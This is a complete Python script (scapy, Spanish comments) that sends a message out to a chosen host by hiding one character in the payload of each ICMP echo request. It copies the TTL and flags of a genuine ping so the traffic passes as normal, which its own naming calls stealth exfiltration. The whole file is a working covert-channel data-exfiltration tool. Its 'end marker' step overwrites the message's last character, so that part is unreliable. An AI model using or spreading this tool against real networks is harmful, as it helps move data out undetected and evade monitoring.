# Stealth.py
import sys
import random
import time
from typing import Tuple, Dict

try:
    from scapy.all import IP, ICMP, Raw, sr1, conf
except ImportError:
    print("Este script requiere scapy. Instala con: pip install scapy")
    sys.exit(1)


def fmt_flags(ip_layer) -> str:
    # Devuelve flags tipo DF/MF/none
    flags = []
    if ip_layer.flags.DF:
        flags.append("DF")
    if ip_layer.flags.MF:
        flags.append("MF")
    return "|".join(flags) if flags else "none"


def extract_fields(ip_pkt) -> Dict[str, str]:
    """Extrae campos relevantes de IP/ICMP para imprimir lado a lado."""
    ip = ip_pkt[IP]
    icmp = ip_pkt[ICMP]
    raw_len = len(bytes(ip_pkt[Raw])) if Raw in ip_pkt else 0
    return {
        "IP.src": str(ip.src),
        "IP.dst": str(ip.dst),
        "IP.ttl": str(ip.ttl),
        "IP.id": str(ip.id),
        "IP.flags": fmt_flags(ip),
        "ICMP.type": str(icmp.type),
        "ICMP.code": str(icmp.code),
        "ICMP.id": str(icmp.id),
        "ICMP.seq": str(icmp.seq),
        "ICMP.data_len": f"{raw_len} B",
    }


def print_block(title: str, sent_fields: Dict[str, str], rcv_fields: Dict[str, str]):
    print(f"\n=== {title} ===")
    print("— Solicitud (Echo Request) —")
    for k, v in sent_fields.items():
        print(f"{k:>12}: {v}")
    if rcv_fields:
        print("— Respuesta (Echo Reply) —")
        for k, v in rcv_fields.items():
            print(f"{k:>12}: {v}")
    else:
        print("— Respuesta (Echo Reply) — timeout")


def one_normal_ping(dst: str, ttl: int = 64, df: bool = True) -> Tuple[Dict[str, str], Dict[str, str]]:
    """Envía un ping normal con payload típico de 56 bytes y devuelve campos de envío/recepción."""
    payload = b'Q' * 56  # Payload típico de ping en Linux
    ip = IP(dst=dst, ttl=ttl, flags="DF" if df else 0)
    ic = ICMP(type=8, code=0)  # Echo Request
    pkt = ip / ic / Raw(load=payload)
    ans = sr1(pkt, timeout=1, verbose=0)
    sent_fields = extract_fields(pkt)
    recv_fields = extract_fields(ans) if ans else {}
    return sent_fields, recv_fields


def stealth_exfil(dst: str, message: str, base_ttl: int, base_df: bool):
    """Envía un carácter por paquete ICMP, replicando TTL/flags del ping real."""
    if not message:
        print("[!] Mensaje vacío: nada que enviar.")
        return

    chars = list(message)
    chars[-1] = 'b'  # Último carácter se marca con 'b'

    # ICMP.id fijo, ICMP.seq incremental
    icmp_id = random.randint(0, 0xFFFF)
    seq = 1

    print("\n=== Tráfico stealth (1 char por paquete) ===")
    for ch in chars:
        # Payload de exactamente 1 byte (el carácter)
        payload = ch.encode("utf-8", errors="ignore")[:1] or b'\x00'
        ip = IP(dst=dst, ttl=base_ttl, flags="DF" if base_df else 0)
        ic = ICMP(type=8, code=0, id=icmp_id, seq=seq)
        pkt = ip / ic / Raw(load=payload)

        # Enviar y esperar respuesta (opcional)
        ans = sr1(pkt, timeout=1, verbose=0)

        sent_fields = extract_fields(pkt)
        recv_fields = extract_fields(ans) if ans else {}
        print_block(f"Paquete {seq} (caracter='{ch if ch != ' ' else '␠'}')", sent_fields, recv_fields)

        seq += 1
        time.sleep(0.1)  # Espaciamiento aumentado para evitar pérdida de paquetes


def main():
    if len(sys.argv) != 3:
        print("Uso: sudo python3 Stealth.py <destino> <mensaje>")
        sys.exit(1)

    dst = sys.argv[1]
    message = sys.argv[2]

    conf.verb = 0  # Menos salida de Scapy

    # 1) Ping real previo para obtener TTL/flags
    sent_prev, recv_prev = one_normal_ping(dst, ttl=64, df=True)
    print_block("Ping real PREVIO", sent_prev, recv_prev)

    # Tomar TTL y flags para tráfico stealth
    try:
        base_ttl = int(sent_prev["IP.ttl"])
    except Exception:
        base_ttl = 64
    base_df = (sent_prev["IP.flags"] == "DF")

    # 2) Enviar tráfico stealth
    stealth_exfil(dst, message, base_ttl=base_ttl, base_df=base_df)

    # 3) Ping real posterior para verificar
    sent_post, recv_post = one_normal_ping(dst, ttl=base_ttl, df=base_df)
    print_block("Ping real POSTERIOR", sent_post, recv_post)


if __name__ == "__main__":
    main()
